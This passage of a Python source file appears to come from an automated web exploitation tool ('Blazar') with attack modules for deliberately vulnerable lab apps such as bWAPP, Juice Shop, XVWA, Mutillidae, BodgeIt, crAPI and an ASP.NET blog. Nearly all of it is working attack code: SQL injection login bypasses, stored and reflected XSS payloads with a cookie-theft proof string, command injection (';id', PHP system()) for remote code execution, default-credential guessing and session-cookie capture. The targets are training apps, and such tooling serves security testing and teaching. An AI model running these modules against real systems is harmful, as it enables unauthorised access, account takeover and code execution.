            "tfText": img_payload,
        }
        for name in ("id", "tfId", "threadid", "forumid"):
            m = re.search(
                rf'(?is)<input[^>]+name=["\']{name}["\'][^>]*value=["\']([^"\']*)["\']',
                body or "",
            )
            if m:
                fields[name] = m.group(1)
        session.post_form(post_url, fields, referer=post_url)
        st2, body2, _ = session.get(post_url)
        hard, soft = _xss_reflected(body2 or "", marker=marker, payload=img_payload)
        if hard or soft or (
            marker in (body2 or "")
            and "onerror" in (body2 or "").lower()
            and "&lt;img" not in (body2 or "").lower()
        ):
            page = "showforum.asp" if "showforum" in post_url.lower() else "showthread.asp"
            return _xss_result(
                proof=(
                    f"Classic ASP stored XSS on {page} "
                    f"(marker={marker}; hard={hard})"
                ),
                marker=marker,
                probe_url=post_url,
                steal_poc=steal,
                app_class="asp_classic",
                extra={"sink": "tfText", "page": page, "mode": "stored"},
                success=True,
                severity="high",
            )

    # Reflected Search.asp — proven on hosted testasp when forum writes 500.
    search_urls = [
        _join(origin, "/Search.asp"),
        _join(origin, "/search.asp"),
    ]
    for search in search_urls:
        st, body, _ = session.get(search)
        if not st or st == 404:
            continue
        if "tfSearch" not in (body or "") and "frmSearch" not in (body or ""):
            # Still try query param — page may already be a results view.
            pass
        probe = f"{search}?tfSearch={quote(img_payload, safe='')}"
        st2, body2, final = session.get(probe)
        if not st2:
            continue
        hard, soft = _xss_reflected(body2 or "", marker=marker, payload=img_payload)
        path_hit = bool(
            re.search(
                rf"(?is)You searched for\s*'[^']*{re.escape(marker)}",
                body2 or "",
            )
        )
        if hard or soft or (
            path_hit
            and "onerror" in (body2 or "").lower()
            and "&lt;img" not in (body2 or "").lower()
        ):
            return _xss_result(
                proof=(
                    f"Classic ASP reflected XSS on Search.asp tfSearch "
                    f"(marker={marker}; hard={hard})"
                ),
                marker=marker,
                probe_url=final or probe,
                steal_poc=steal,
                app_class="asp_classic",
                extra={"sink": "tfSearch", "page": "Search.asp", "mode": "reflected"},
                success=True,
                severity="high",
            )
    return ExploitResult(
        module="xss",
        success=False,
        proof=(
            "Classic ASP XSS not confirmed "
            "(showthread/showforum stored + Search.asp reflected)"
        ),
        severity="info",
        app_class="asp_classic",
    )


def _aspnet_login_urls(origin: str) -> list[str]:
    return [
        _join(origin, "/login.aspx"),
        _join(origin, "/Login.aspx"),
    ]


def attack_aspnet_login(base_url: str) -> ExploitResult:
    """ASP.NET acublog login: SQLi bypass + lab creds (tbUsername/tbPassword)."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    attempts: list[tuple[str, str, str]] = [
        ("SQLi bypass", "admin'--", "x"),
        ("SQLi OR", "' or 1=1--", "x"),
        ("lab pair", "admin", "none"),
    ]
    env_creds = _creds_from_env()
    if env_creds:
        attempts.insert(0, ("env creds", env_creds[0], env_creds[1]))
    last_note = "no login.aspx response"
    for login_url in _aspnet_login_urls(origin):
        status, body, _ = session.get(login_url)
        if status == 0 or status == 404:
            last_note = f"{login_url} status={status}"
            continue
        hidden = _aspnet_hidden_fields(body or "")
        for label, user, passwd in attempts:
            fields = dict(hidden)
            fields.update(
                {
                    "tbUsername": user,
                    "tbPassword": passwd,
                    "btnLogin": "Login",
                }
            )
            post_status, post_body, final = session.post_form(
                login_url, fields, referer=login_url
            )
            check_body = post_body or ""
            check_status = post_status
            if "login.aspx" in (final or "").lower() or not _aspnet_looks_logged_in(check_body):
                st2, body2, _ = session.get(_join(origin, "/Default.aspx"))
                if st2:
                    check_status = st2
                    check_body = body2 or check_body
            if check_status and _aspnet_looks_logged_in(check_body):
                cookie = session.cookie_header()
                if cookie:
                    os.environ["SESSION_COOKIE"] = cookie
                    os.environ["BLAZAR_HTTP_COOKIE"] = cookie
                return ExploitResult(
                    module="login",
                    success=True,
                    proof=(
                        f"ASP.NET admin session via {label} on {login_url} "
                        f"user={user!r} password={passwd!r} "
                        f"(status={check_status}; logout/admin markers present)"
                    ),
                    artifacts={
                        "user": user,
                        "password": passwd,
                        "cookie_names": ",".join(
                            c.name for c in session.jar if getattr(c, "name", None)
                        ),
                        "login_path": login_url,
                        "method": label,
                    },
                    severity="critical",
                    app_class="asp_net",
                )
            last_note = f"{login_url} status={check_status} (not authenticated)"
    return ExploitResult(
        module="login",
        success=False,
        proof=f"ASP.NET login not proven — {last_note}",
        severity="info",
        app_class="asp_net",
    )


def attack_aspnet_sqli(base_url: str) -> ExploitResult:
    """Boolean SQLi on Comments.aspx?id= (acublog) when ASP.NET is evidenced."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    # Reuse operator session when login already succeeded.
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")
    base = _join(origin, "/Comments.aspx?id=2")
    s_ok, body_ok, _ = session.get(base)
    if s_ok == 404 or s_ok == 0:
        return ExploitResult(
            module="sqli",
            success=False,
            proof=f"ASP.NET Comments.aspx missing (status={s_ok})",
            severity="info",
            app_class="asp_net",
        )
    true_url = _join(origin, "/Comments.aspx?id=" + quote("2 AND 1=1", safe=""))
    false_url = _join(origin, "/Comments.aspx?id=" + quote("2 AND 1=2", safe=""))
    wide_url = _join(origin, "/Comments.aspx?id=" + quote("2 OR 1=1", safe=""))
    s_t, body_t, _ = session.get(true_url)
    s_f, body_f, _ = session.get(false_url)
    s_w, body_w, _ = session.get(wide_url)
    len_ok = len(body_ok or "")
    len_t = len(body_t or "")
    len_f = len(body_f or "")
    len_w = len(body_w or "")
    boolean_hit = (
        s_t == 200
        and s_f == 200
        and len_t > len_f * 12 // 10
        and (len_t - len_f) >= 200
    )
    expanded = s_w == 200 and len_w > max(len_ok * 12 // 10, len_ok + 200)
    if boolean_hit or expanded:
        return ExploitResult(
            module="sqli",
            success=True,
            proof=(
                f"ASP.NET boolean SQLi on Comments.aspx?id= "
                f"(true={len_t}B false={len_f}B wide={len_w}B; "
                f"boolean={boolean_hit} expanded={expanded})"
            ),
            artifacts={
                "endpoint": base,
                "true_bytes": str(len_t),
                "false_bytes": str(len_f),
                "wide_bytes": str(len_w),
            },
            severity="high",
            app_class="asp_net",
        )
    return ExploitResult(
        module="sqli",
        success=False,
        proof=(
            f"ASP.NET Comments SQLi not confirmed "
            f"(baseline={s_ok} true={s_t}/{len_t} false={s_f}/{len_f})"
        ),
        severity="info",
        app_class="asp_net",
    )


def attack_aspnet_xss(base_url: str) -> ExploitResult:
    """Stored comment XSS + NewsAd javascript: iframe (acublog evidence path)."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")
    marker = f"BlazarAspNetXss{uuid.uuid4().hex[:8]}"
    img_payload = f'<img src=x onerror=document.title="{marker}">'
    # 1) Stored XSS via Comments.aspx
    comments = _join(origin, "/Comments.aspx?id=2")
    st, body, _ = session.get(comments)
    if st and st != 404:
        fields = _aspnet_hidden_fields(body or "")
        # acublog submit control is btnSend ("Send comment"), not btnSave.
        fields.update({"tbComment": img_payload, "btnSend": "Send comment"})
        session.post_form(comments, fields, referer=comments)
        st2, body2, _ = session.get(comments)
        hard, soft = _xss_reflected(body2 or "", marker=marker, payload=img_payload)
        if hard or soft:
            steal = _preview_steal_poc("ASP.NET Comments.aspx stored XSS")
            return _xss_result(
                proof=(
                    f"ASP.NET stored XSS on Comments.aspx tbComment "
                    f"(marker={marker}; hard={hard})"
                ),
                marker=marker,
                probe_url=comments,
                steal_poc=steal,
                app_class="asp_net",
                extra={"sink": "tbComment", "page": "Comments.aspx"},
                success=True,
                severity="high",
            )
    # 2) NewsAd javascript: iframe sink
    newsad = (
        _join(origin, "/ReadNews.aspx")
        + "?id=2&NewsAd="
        + quote(f"javascript:alert('{marker}')", safe="")
    )
    st3, body3, _ = session.get(newsad)
    hard3, soft3 = _xss_reflected(
        body3 or "",
        marker=marker,
        payload=f"javascript:alert('{marker}')",
    )
    # Match src="javascript:…'marker'…" — nested quotes must not truncate.
    if (hard3 or soft3) and re.search(
        rf'''(?is)<iframe[^>]*\bsrc\s*=\s*(?:"javascript:[^"]*{re.escape(marker)}[^"]*"|'javascript:[^']*{re.escape(marker)}[^']*')''',
        body3 or "",
    ):
        return _xss_result(
            proof=(
                f"ASP.NET NewsAd javascript: iframe XSS on ReadNews.aspx "
                f"(marker={marker})"
            ),
            marker=marker,
            probe_url=newsad[:220],
            steal_poc=f"ReadNews.aspx?id=2&NewsAd=javascript:alert(document.cookie)",
            app_class="asp_net",
            extra={"sink": "NewsAd", "page": "ReadNews.aspx"},
            success=True,
            severity="high",
        )
    return ExploitResult(
        module="xss",
        success=False,
        proof="ASP.NET XSS not confirmed on Comments.aspx / ReadNews NewsAd",
        severity="info",
        app_class="asp_net",
    )


# ---------------------------------------------------------------------------
# Registry + entry point
# ---------------------------------------------------------------------------


# ---------------------------------------------------------------------------
# bWAPP / Juice Shop / SQLi-Labs / XVWA / Mutillidae / BodgeIt
# ---------------------------------------------------------------------------


def _bwapp_authed(body: str) -> bool:
    text = body or ""
    if "Welcome Bee" in text or ("Logout" in text and "bWAPP" in text and "login.php" not in text.lower()):
        return True
    if "Welcome" in text and "Logout" in text and "portal.php" in text.lower():
        return True
    return False


def attack_bwapp_login(base_url: str) -> ExploitResult:
    """bWAPP bee/bug login → portal Welcome Bee proof (security_level=0)."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    login_url = _join(origin, "/login.php")
    env = _creds_from_env()
    candidates = [env] if env else []
    candidates.append(BWAPP_DEFAULT_CREDS)
    last = "no attempt"
    for user, password in candidates:
        if not user:
            continue
        st, body, _ = session.get(login_url)
        if st == 0:
            last = body
            continue
        fields = {
            "login": user,
            "password": password,
            "security_level": "0",
            "form": "submit",
        }
        pst, pbody, final = session.post_form(login_url, fields, referer=login_url)
        check = pbody
        if "portal" not in (final or "").lower() and "Welcome" not in (pbody or ""):
            _, check, _ = session.get(_join(origin, "/portal.php"))
        if _bwapp_authed(check) or ("Welcome Bee" in (check or "") and "Logout" in (check or "")):
            cookie = session.cookie_header()
            if cookie:
                os.environ["SESSION_COOKIE"] = cookie
            return ExploitResult(
                module="login",
                success=True,
                proof=(
                    f"bWAPP login succeeded as user={user!r} password={password!r} — "
                    f"portal Welcome/Logout proven (security_level=0)"
                ),
                artifacts={
                    "user": user,
                    "password": password,
                    "cookie_names": ",".join(
                        c.name for c in session.jar if getattr(c, "name", None)
                    ),
                    "dashboard_title": _page_title(check),
                },
                severity="critical",
                app_class="bwapp",
            )
        last = f"login failed user={user!r} status={pst}"
    return ExploitResult(
        module="login",
        success=False,
        proof=f"bWAPP login not confirmed: {last}",
        severity="high",
        app_class="bwapp",
    )


def _bwapp_session(base_url: str) -> tuple[HttpSession, ExploitResult | None]:
    session = HttpSession()
    origin = _origin_from_url(base_url)
    existing = str(os.environ.get("SESSION_COOKIE", "")).strip()
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")
        st, body, _ = session.get(_join(origin, "/portal.php"))
        if st and _bwapp_authed(body):
            return session, None
    login = attack_bwapp_login(base_url)
    if not login.success:
        return session, login
    # Rebuild session from env cookie set by login.
    session = HttpSession()
    cookie = str(os.environ.get("SESSION_COOKIE", "")).strip()
    if cookie:
        session.set_cookie_header(cookie, domain=urlparse(origin).hostname or "")
    return session, None


def attack_bwapp_cmdi(base_url: str) -> ExploitResult:
    """bWAPP OS command injection on /commandi.php → uid= proof."""
    session, err = _bwapp_session(base_url)
    if err:
        return ExploitResult(
            module="cmdi",
            success=False,
            proof=f"bWAPP cmdi blocked on auth: {err.proof}",
            severity="high",
            app_class="bwapp",
        )
    origin = _origin_from_url(base_url)
    url = _join(origin, "/commandi.php")
    fields = {"target": "www.nsa.gov;id", "form": "submit"}
    st, body, _ = session.post_form(url, fields, referer=url)
    if "uid=" in (body or ""):
        uid = re.search(r"uid=\d+[^\n<]{0,120}", body or "")
        proof_out = uid.group(0) if uid else "uid= present"
        return ExploitResult(
            module="cmdi",
            success=True,
            proof=f"bWAPP OS command injection RCE on /commandi.php — {proof_out}",
            artifacts={"rce_stdout": proof_out, "endpoint": url},
            severity="critical",
            app_class="bwapp",
        )
    # PHP code injection fallback
    php_url = _join(origin, "/phpi.php") + "?message=" + quote("${system('id')}", safe="")
    st2, body2, _ = session.get(php_url)
    if "uid=" in (body2 or ""):
        uid = re.search(r"uid=\d+[^\n<]{0,120}", body2 or "")
        proof_out = uid.group(0) if uid else "uid= present"
        return ExploitResult(
            module="cmdi",
            success=True,
            proof=f"bWAPP PHP code injection RCE on /phpi.php — {proof_out}",
            artifacts={"rce_stdout": proof_out, "endpoint": php_url[:220]},
            severity="critical",
            app_class="bwapp",
        )
    return ExploitResult(
        module="cmdi",
        success=False,
        proof=f"bWAPP cmdi/phpi not confirmed (commandi status={st})",
        severity="medium",
        app_class="bwapp",
    )


def attack_bwapp_sqli(base_url: str) -> ExploitResult:
    """bWAPP SQLi GET/Search on /sqli_1.php."""
    session, err = _bwapp_session(base_url)
    if err:
        return ExploitResult(
            module="sqli",
            success=False,
            proof=f"bWAPP sqli blocked on auth: {err.proof}",
            severity="high",
            app_class="bwapp",
        )
    origin = _origin_from_url(base_url)
    url = (
        _join(origin, "/sqli_1.php")
        + "?title="
        + quote("1' OR '1'='1", safe="")
        + "&action=search"
    )
    st, body, _ = session.get(url)
    low = (body or "").lower()
    hits = sum(1 for tok in ("iron man", "g.i. joe", "movie", "release", "ticket") if tok in low)
    if st == 200 and hits >= 2:
        return ExploitResult(
            module="sqli",
            success=True,
            proof=f"bWAPP SQLi on /sqli_1.php — multi-row movie dump (status={st})",
            artifacts={"endpoint": url[:220], "body_excerpt": (body or "")[:400]},
            severity="high",
            app_class="bwapp",
        )
    return ExploitResult(
        module="sqli",
        success=False,
        proof=f"bWAPP SQLi not confirmed on /sqli_1.php (status={st})",
        severity="medium",
        app_class="bwapp",
    )


def attack_bwapp_xss(base_url: str) -> ExploitResult:
    """bWAPP reflected XSS on /xss_get.php when authed."""
    session, err = _bwapp_session(base_url)
    if err:
        # Fall through to generic form XSS unauth surfaces.
        return attack_form_xss(base_url)
    origin = _origin_from_url(base_url)
    marker = f"BlazarXss{uuid.uuid4().hex[:6]}"
    payload = f'<script>alert("{marker}")</script>'
    url = (
        _join(origin, "/xss_get.php")
        + "?firstname="
        + quote(payload, safe="")
        + "&lastname=x&form=submit"
    )
    st, body, _ = session.get(url)
    if marker in (body or "") and "<script>" in (body or "").lower():
        return ExploitResult(
            module="xss",
            success=True,
            proof=f"bWAPP reflected XSS on /xss_get.php marker={marker}",
            artifacts={"endpoint": url[:220], "marker": marker},
            severity="high",
            app_class="bwapp",
        )
    return attack_form_xss(base_url)


def attack_juice_login(base_url: str) -> ExploitResult:
    """OWASP Juice Shop login via auth SQLi → admin JWT."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    login_url = urljoin(origin.rstrip("/") + "/", "rest/user/login")
    payloads = (
        {"email": "' or 1=1--", "password": "x"},
        {"email": "admin@juice-sh.op'--", "password": "x"},
    )
    for body_obj in payloads:
        st, body, _ = session.request(
            "POST",
            login_url,
            data=json.dumps(body_obj).encode("utf-8"),
            content_type="application/json",
            headers={"Accept": "application/json"},
            timeout=15.0,
        )
        if st not in {200, 201} or not body:
            continue
        try:
            data = json.loads(body)
        except json.JSONDecodeError:
            continue
        auth = data.get("authentication") if isinstance(data, dict) else None
        token = ""
        role = ""
        email = ""
        if isinstance(auth, dict):
            token = str(auth.get("token") or "")
            bid = auth.get("bid")
            # decode role from nested if present in token payload printed elsewhere
            um = re.search(r'"email"\s*:\s*"([^"]+)"', body)
            email = um.group(1) if um else ""
            if "admin@juice-sh.op" in body or '"role":"admin"' in body.replace(" ", ""):
                role = "admin"
            elif "role" in body:
                rm = re.search(r'"role"\s*:\s*"([^"]+)"', body)
                role = rm.group(1) if rm else ""
        if len(token) >= 20:
            return ExploitResult(
                module="login",
                success=True,
                proof=(
                    f"Juice Shop auth SQLi login via {login_url} — "
                    f"JWT issued (role={role or 'user'}; email={email or 'n/a'})"
                ),
                artifacts={
                    "endpoint": login_url,
                    "token_len": str(len(token)),
                    "role": role,
                    "email": email,
                    "vector": "auth_sqli",
                },
                severity="critical",
                app_class="juice_shop",
            )
    return ExploitResult(
        module="login",
        success=False,
        proof=f"Juice Shop auth SQLi login not confirmed on {login_url}",
        severity="high",
        app_class="juice_shop",
    )


def attack_juice_sqli(base_url: str) -> ExploitResult:
    """Juice Shop product search /q SQLi or reuse auth SQLi as login proof."""
    login = attack_juice_login(base_url)
    if login.success:
        return ExploitResult(
            module="sqli",
            success=True,
            proof=f"Juice Shop SQLi (auth) — {login.proof}",
            artifacts=login.artifacts,
            severity="critical",
            app_class="juice_shop",
        )
    session = HttpSession()
    origin = _origin_from_url(base_url)
    url = urljoin(origin.rstrip("/") + "/", "rest/products/search") + "?q=" + quote(
        "')) OR 1=1--", safe=""
    )
    st, body, _ = session.get(url, timeout=12.0)
    if st == 200 and body and body.count('"id"') >= 5:
        return ExploitResult(
            module="sqli",
            success=True,
            proof=f"Juice Shop product search SQLi dump via {url.split('?',1)[0]}",
            artifacts={"endpoint": url[:220], "body_excerpt": body[:400]},
            severity="high",
            app_class="juice_shop",
        )
    return ExploitResult(
        module="sqli",
        success=False,
        proof="Juice Shop SQLi not confirmed",
        severity="medium",
        app_class="juice_shop",
    )


def attack_sqli_labs_sqli(base_url: str) -> ExploitResult:
    """SQLi-Labs Less-1 error/data oracle."""
    # Force generic id= path under this class.
    origin = _origin_from_url(base_url)
    return attack_generic_sqli(_join(origin, "/Less-1/?id=1"))


def attack_xvwa_login(base_url: str) -> ExploitResult:
    session = HttpSession()
    origin = _origin_from_url(base_url)
    # Preserve /xvwa prefix when present.
    login_url = _join_app(base_url if "/xvwa" in base_url.lower() else _join(origin, "/xvwa/"), "/login.php")
    if "/xvwa" not in login_url.lower():
        login_url = _join(origin, "/xvwa/login.php")
    for user, password in (("admin", "admin"), ("admin", "password"), ("xvwa", "xvwa")):
        env = _creds_from_env()
        cand = [env] if env else []
        cand.append((user, password))
        for u, p in cand:
            if not u:
                continue
            st, body, final = session.post_form(
                login_url,
                {"username": u, "password": p},
                referer=login_url,
            )
            check = body
            _, portal, _ = session.get(_join(origin, "/xvwa/"))
            check = portal or body
            if "Logout" in (check or "") and ("Admin" in (check or "") or "Welcome" in (check or "") or u in (check or "")):
                cookie = session.cookie_header()
                if cookie:
                    os.environ["SESSION_COOKIE"] = cookie
                return ExploitResult(
                    module="login",
                    success=True,
                    proof=f"XVWA login succeeded as user={u!r} — Logout/Admin menu proven",
                    artifacts={"user": u, "endpoint": login_url},
                    severity="critical",
                    app_class="xvwa",
                )
    return ExploitResult(
        module="login",
        success=False,
        proof="XVWA login not confirmed",
        severity="high",
        app_class="xvwa",
    )


def attack_xvwa_cmdi(base_url: str) -> ExploitResult:
    session = HttpSession()
    origin = _origin_from_url(base_url)
    # Ensure session
    login = attack_xvwa_login(base_url)
    cookie = str(os.environ.get("SESSION_COOKIE", "")).strip()
    if cookie:
        session.set_cookie_header(cookie, domain=urlparse(origin).hostname or "")
    url = _join(origin, "/xvwa/vulnerabilities/cmdi/") + "?target=" + quote(
        "127.0.0.1;id", safe=""
    )
    st, body, _ = session.get(url)
    if "uid=" in (body or ""):
        uid = re.search(r"uid=\d+[^\n<]{0,120}", body or "")
        proof_out = uid.group(0) if uid else "uid= present"
        return ExploitResult(
            module="cmdi",
            success=True,
            proof=f"XVWA command injection RCE — {proof_out}",
            artifacts={"rce_stdout": proof_out, "endpoint": url[:220]},
            severity="critical",
            app_class="xvwa",
        )
    return ExploitResult(
        module="cmdi",
        success=False,
        proof=f"XVWA cmdi not confirmed (status={st}; login_ok={login.success})",
        severity="medium",
        app_class="xvwa",
    )


def attack_xvwa_sqli(base_url: str) -> ExploitResult:
    session = HttpSession()
    origin = _origin_from_url(base_url)
    attack_xvwa_login(base_url)
    cookie = str(os.environ.get("SESSION_COOKIE", "")).strip()
    if cookie:
        session.set_cookie_header(cookie, domain=urlparse(origin).hostname or "")
    url = _join(origin, "/xvwa/vulnerabilities/sqli/")
    # Baseline single-item vs OR-expansion on itemcode.
    st0, body0, _ = session.post_form(url, {"item": "1", "search": ""}, referer=url)
    st, body, _ = session.post_form(
        url, {"item": "1 OR 1=1", "search": ""}, referer=url
    )
    base_len = len(body0 or "")
    wide_len = len(body or "")
    low = (body or "").lower()
    name_hits = len(re.findall(r"(?i)>\s*Name\s*<", body or ""))
    expanded = wide_len > base_len + 1500 or name_hits >= 3
    if st == 200 and expanded:
        return ExploitResult(
            module="sqli",
            success=True,
            proof=(
                f"XVWA SQLi on /vulnerabilities/sqli/ via item=1 OR 1=1 "
                f"(baseline_len={base_len} → inject_len={wide_len}; name_hits={name_hits})"
            ),
            artifacts={
                "endpoint": url,
                "payload": "1 OR 1=1",
                "baseline_len": str(base_len),
                "inject_len": str(wide_len),
                "body_excerpt": (body or "")[:400],
            },
            severity="high",
            app_class="xvwa",
        )
    return ExploitResult(
        module="sqli",
        success=False,
        proof=f"XVWA SQLi not confirmed (status={st} baseline={base_len} inject={wide_len})",
        severity="medium",
        app_class="xvwa",
    )


def attack_mutillidae_login(base_url: str) -> ExploitResult:
    """Mutillidae login SQLi → Logged In Admin heading."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    login_url = _join(origin, "/index.php?page=login.php")
    payloads = (
        ("admin", "' or 1=1-- "),
        ("' or 1=1-- ", "x"),
        ("admin' or '1'='1", "admin' or '1'='1"),
        ("admin", "admin"),
    )
    for user, password in payloads:
        session.get(login_url)
        st, body, _ = session.post_form(
            login_url,
            {
                "username": user,
                "password": password,
                "login-php-submit-button": "Login",
                "page": "login.php",
            },
            referer=login_url,
        )
        heading = ""
        m = re.search(
            r'idSystemInformationHeading[^>]*>([^<]+)', body or "", re.I
        )
        if m:
            heading = m.group(1).strip()
        if heading.lower().startswith("logged in") and "not logged" not in heading.lower():
            cookie = session.cookie_header()
            if cookie:
                os.environ["SESSION_COOKIE"] = cookie
            return ExploitResult(
                module="login",
                success=True,
                proof=f"Mutillidae login SQLi — heading={heading!r}",
                artifacts={"heading": heading, "user_payload": user, "endpoint": login_url},
                severity="critical",
                app_class="mutillidae",
            )
    return ExploitResult(
        module="login",
        success=False,
        proof="Mutillidae login SQLi not confirmed",
        severity="high",
        app_class="mutillidae",
    )


def attack_mutillidae_sqli(base_url: str) -> ExploitResult:
    login = attack_mutillidae_login(base_url)
    if login.success:
        return ExploitResult(
            module="sqli",
            success=True,
            proof=f"Mutillidae SQLi (auth bypass) — {login.proof}",
            artifacts=login.artifacts,
            severity="critical",
            app_class="mutillidae",
        )
    return ExploitResult(
        module="sqli",
        success=False,
        proof="Mutillidae SQLi not confirmed",
        severity="medium",
        app_class="mutillidae",
    )


def attack_bodgeit_login(base_url: str) -> ExploitResult:
    """BodgeIt login / admin page proof (register+login or admin.jsp disclosure)."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    base = _join(origin, "/bodgeit/")
    # Visible admin page without auth is already an access finding.
    admin_url = _join(origin, "/bodgeit/admin.jsp")
    st_a, body_a, _ = session.get(admin_url)
    admin_open = st_a == 200 and "Admin page" in (body_a or "")
    # Register a fresh user then login.
    user = f"blazar{uuid.uuid4().hex[:8]}@test.local"
    password = "Blazar1!"
    reg_url = _join(origin, "/bodgeit/register.jsp")
    session.get(reg_url)
    session.post_form(
        reg_url,
        {
            "username": user,
            "password1": password,
            "password2": password,
        },
        referer=reg_url,
    )
    login_url = _join(origin, "/bodgeit/login.jsp")
    st, body, _ = session.post_form(
        login_url,
        {"username": user, "password": password},
        referer=login_url,
    )
    logged = "Logout" in (body or "") or user.split("@")[0] in (body or "") or "logged in" in (body or "").lower()
    # Basket page often shows username when authed
    if not logged:
        _, basket, _ = session.get(_join(origin, "/bodgeit/basket.jsp"))
        logged = user.split("@")[0] in (basket or "") or "Logout" in (basket or "")
    if logged or admin_open:
        cookie = session.cookie_header()
        if cookie:
            os.environ["SESSION_COOKIE"] = cookie
        bits = []
        if logged:
            bits.append(f"registered+login as {user}")
        if admin_open:
            bits.append("unauth /bodgeit/admin.jsp Admin page reachable")
        return ExploitResult(
            module="login",
            success=True,
            proof="BodgeIt access — " + "; ".join(bits),
            artifacts={
                "user": user if logged else "",
                "admin_open": str(admin_open),
                "endpoint": login_url if logged else admin_url,
            },
            severity="high" if logged else "medium",
            app_class="bodgeit",
        )
    # XSS already proven elsewhere — report login miss clearly.
    return ExploitResult(
        module="login",
        success=False,
        proof=f"BodgeIt login/admin not confirmed (admin_open={admin_open})",
        severity="medium",
        app_class="bodgeit",
    )


def attack_bodgeit_xss(base_url: str) -> ExploitResult:
    """BodgeIt reflected XSS on search.jsp."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    marker = f"BlazarXss{uuid.uuid4().hex[:6]}"
    payload = f'<script>alert("{marker}")</script>'
    url = _join(origin, "/bodgeit/search.jsp") + "?q=" + quote(payload, safe="")
    st, body, _ = session.get(url)
    if marker in (body or ""):
        return ExploitResult(
            module="xss",
            success=True,
            proof=f"BodgeIt reflected XSS on /bodgeit/search.jsp marker={marker}",
            artifacts={"endpoint": url[:220], "marker": marker},
            severity="high",
            app_class="bodgeit",
        )
    return attack_form_xss(base_url)


ModuleFn = Callable[[str], ExploitResult]


ASP_MODULES: dict[str, ModuleFn] = {
    "login": attack_asp_login,
    "sqli": attack_asp_sqli,
    "cmdi": attack_asp_lfi,
    "lfi": attack_asp_lfi,
    "xss": attack_asp_xss,
}

ASPNET_MODULES: dict[str, ModuleFn] = {
    "login": attack_aspnet_login,
    "sqli": attack_aspnet_sqli,
    "xss": attack_aspnet_xss,
}

DVWA_MODULES: dict[str, ModuleFn] = {
    "login": attack_dvwa_login,
    "sqli": attack_dvwa_sqli,
    "cmdi": attack_dvwa_cmdi,
    "upload": attack_dvwa_upload,
    "xss": attack_dvwa_xss,
    "csrf": attack_dvwa_csrf,
    "standing": attack_dvwa_standing,
}

GRAPHQL_MODULES: dict[str, ModuleFn] = {
    "cmdi": attack_graphql_cmdi,
    "xss": attack_graphql_xss,
    "sqli": attack_graphql_sqli,
    "ssrf": attack_graphql_ssrf,
    "idor": attack_graphql_idor,
    "graphql_exfil": attack_graphql_exfil,
    "graphql_batch": attack_graphql_batch_login,
    "login": attack_graphql_batch_login,
}

REST_MODULES: dict[str, ModuleFn] = {
    "login": attack_rest_login,
    "cmdi": attack_rest_cmdi,
    "sqli": attack_rest_sqli,
    "xxe": attack_rest_xxe,
    # Evidence-gated web sinks often co-exist with OpenAPI; reuse shared helpers.
    "xss": attack_form_xss,
    "idor": attack_generic_idor,
    "upload": attack_generic_upload,
    "ssrf": attack_form_ssrf,
    "lfi": attack_generic_lfi,
}

BWAPP_MODULES: dict[str, ModuleFn] = {
    "login": attack_bwapp_login,
    "cmdi": attack_bwapp_cmdi,
    "sqli": attack_bwapp_sqli,
    "xss": attack_bwapp_xss,
}

JUICE_MODULES: dict[str, ModuleFn] = {
    "login": attack_juice_login,
    "sqli": attack_juice_sqli,
    "auto": attack_juice_login,
}

SQLI_LABS_MODULES: dict[str, ModuleFn] = {
    "sqli": attack_sqli_labs_sqli,
    "auto": attack_sqli_labs_sqli,
}

XVWA_MODULES: dict[str, ModuleFn] = {
    "login": attack_xvwa_login,
    "cmdi": attack_xvwa_cmdi,
    "sqli": attack_xvwa_sqli,
}

MUTILLIDAE_MODULES: dict[str, ModuleFn] = {
    "login": attack_mutillidae_login,
    "sqli": attack_mutillidae_sqli,
}


def attack_crapi_login(base_url: str) -> ExploitResult:
    """crAPI JWT login (default admin or fresh signup)."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    login_url = urljoin(origin.rstrip("/") + "/", "identity/api/auth/login")
    signup_url = urljoin(origin.rstrip("/") + "/", "identity/api/auth/signup")
    env = _creds_from_env()
    candidates: list[tuple[str, str]] = []
    if env:
        # env is user/pass — treat user as email if @ present else synthesize
        user, password = env
        email = user if "@" in user else f"{user}@example.com"
        candidates.append((email, password))
    candidates.extend(
        [
            ("admin@example.com", "Admin!123"),
            ("test@example.com", "Test!123"),
        ]
    )
    # Fresh signup fallback
    fresh_email = f"blazar{uuid.uuid4().hex[:8]}@wave2.local"
    fresh_pass = "Wave2Pass!"
    session.request(
        "POST",
        signup_url,
        data=json.dumps(
            {
                "email": fresh_email,
                "password": fresh_pass,
                "name": "Blazar",
                "number": "+10000000000",
            }
        ).encode("utf-8"),
        content_type="application/json",
        headers={"Accept": "application/json"},
        timeout=15.0,
    )
    candidates.insert(0, (fresh_email, fresh_pass))
    for email, password in candidates:
        st, body, _ = session.request(
            "POST",
            login_url,
            data=json.dumps({"email": email, "password": password}).encode("utf-8"),
            content_type="application/json",
            headers={"Accept": "application/json"},
            timeout=15.0,
        )
        if st not in {200, 201} or not body:
            continue
        try:
            data = json.loads(body)
        except json.JSONDecodeError:
            continue
        token = str(data.get("token") or "")
        if len(token) < 20:
            continue
        role = ""
        try:
            payload = token.split(".")[1] + "=="
            claims = json.loads(base64.urlsafe_b64decode(payload))
            role = str(claims.get("role") or "")
        except Exception:  # noqa: BLE001
            role = ""
        # IDOR probe: other user's order
        idor_note = ""
        order_url = urljoin(origin.rstrip("/") + "/", "workshop/api/shop/orders/1")
        st2, body2, _ = session.request(
            "GET",
            order_url,
            headers={"Authorization": f"Bearer {token}", "Accept": "application/json"},
            timeout=12.0,
        )
        if st2 == 200 and body2 and "email" in body2:
            em = re.search(r'"email"\s*:\s*"([^"]+)"', body2)
